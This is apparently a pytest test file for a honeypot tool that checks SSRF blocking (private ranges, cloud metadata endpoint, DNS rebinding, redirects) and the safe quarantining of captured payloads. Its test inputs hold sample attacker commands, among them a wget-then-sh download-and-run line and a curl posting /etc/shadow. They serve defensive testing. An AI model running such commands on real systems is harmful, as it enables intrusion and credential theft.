import http.server
import os
import socket
import threading

import pytest

from shadowpot import safefetch
from shadowpot.trap import PayloadTrap


@pytest.mark.parametrize(
    "url",
    [
        "http://127.0.0.1:9095/event",
        "http://localhost/",
        "http://2130706433/",  # decimal 127.0.0.1
        "http://0x7f000001/",  # hex 127.0.0.1
        "http://0.0.0.0:8080/",
        "http://10.42.0.1:8000/api/v1/alerts",
        "http://192.168.1.1/",
        "http://169.254.169.254/latest/meta-data/",
        "http://[::1]/",
        "http://[::ffff:127.0.0.1]/",
        "http://100.64.0.1/",  # CGNAT / Tailscale
    ],
)
def test_internal_destinations_are_blocked(url):
    with pytest.raises(safefetch.BlockedDestination):
        safefetch.fetch(url, max_bytes=1024)


def test_non_http_schemes_are_blocked():
    with pytest.raises(safefetch.BlockedDestination):
        safefetch.fetch("file:///etc/passwd", max_bytes=1024)


def _fake_resolver(answers):
    def getaddrinfo(host, port, *args, **kwargs):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (a, port)) for a in answers[host]]

    return getaddrinfo


def test_name_resolving_to_private_address_is_blocked(monkeypatch):
    monkeypatch.setattr(socket, "getaddrinfo", _fake_resolver({"evil.example": ["10.0.0.5"]}))
    with pytest.raises(safefetch.BlockedDestination, match="non-public"):
        safefetch.fetch("http://evil.example/x.sh", max_bytes=1024)


def test_mixed_public_and_private_answers_are_blocked(monkeypatch):
    monkeypatch.setattr(socket, "getaddrinfo", _fake_resolver({"rebind.example": ["93.184.215.14", "127.0.0.1"]}))
    with pytest.raises(safefetch.BlockedDestination, match="mixes"):
        safefetch.fetch("http://rebind.example/x.sh", max_bytes=1024)


class _Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/redirect-internal":
            self.send_response(302)
            self.send_header("Location", "http://169.254.169.254/latest/meta-data/")
            self.end_headers()
            return
        body = b"#!/bin/sh\necho stage2\n" * 10
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


@pytest.fixture
def server(monkeypatch):
    # Treat this test server's loopback address as "public" and nothing else.
    real = safefetch.is_public
    monkeypatch.setattr(safefetch, "is_public", lambda a: a == "127.0.0.1" or (a != "127.0.0.1" and real(a)))
    httpd = http.server.HTTPServer(("127.0.0.1", 0), _Handler)
    thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    thread.start()
    yield f"http://127.0.0.1:{httpd.server_address[1]}"
    httpd.shutdown()


def test_redirect_to_internal_address_is_blocked(server):
    with pytest.raises(safefetch.BlockedDestination):
        safefetch.fetch(f"{server}/redirect-internal", max_bytes=1024)


def test_public_payload_is_captured_without_exec_bits(server, tmp_path):
    trap = PayloadTrap(quarantine_dir=str(tmp_path))
    result = trap.analyze_command(f"cd /tmp; wget {server}/bins.sh; sh bins.sh")
    captured = result["captured_files"][0]
    assert captured["downloaded"] is True
    assert captured["size_bytes"] == len(b"#!/bin/sh\necho stage2\n" * 10)
    mode = os.stat(captured["quarantine_path"]).st_mode & 0o777
    assert mode == 0o600


def test_payload_size_is_capped(server, tmp_path, monkeypatch):
    monkeypatch.setattr("shadowpot.trap.MAX_PAYLOAD_BYTES", 64)
    trap = PayloadTrap(quarantine_dir=str(tmp_path))
    captured = trap.analyze_command(f"curl {server}/x")["captured_files"][0]
    assert captured["size_bytes"] <= 64
    assert captured["truncated"] is True


def test_trap_reports_ssrf_attempt_and_writes_nothing(tmp_path):
    trap = PayloadTrap(quarantine_dir=str(tmp_path))
    result = trap.analyze_command("curl http://127.0.0.1:9095/event -d @/etc/shadow")
    captured = result["captured_files"][0]
    assert captured["downloaded"] is False
    assert "blocked" in captured
    assert os.listdir(tmp_path) == []
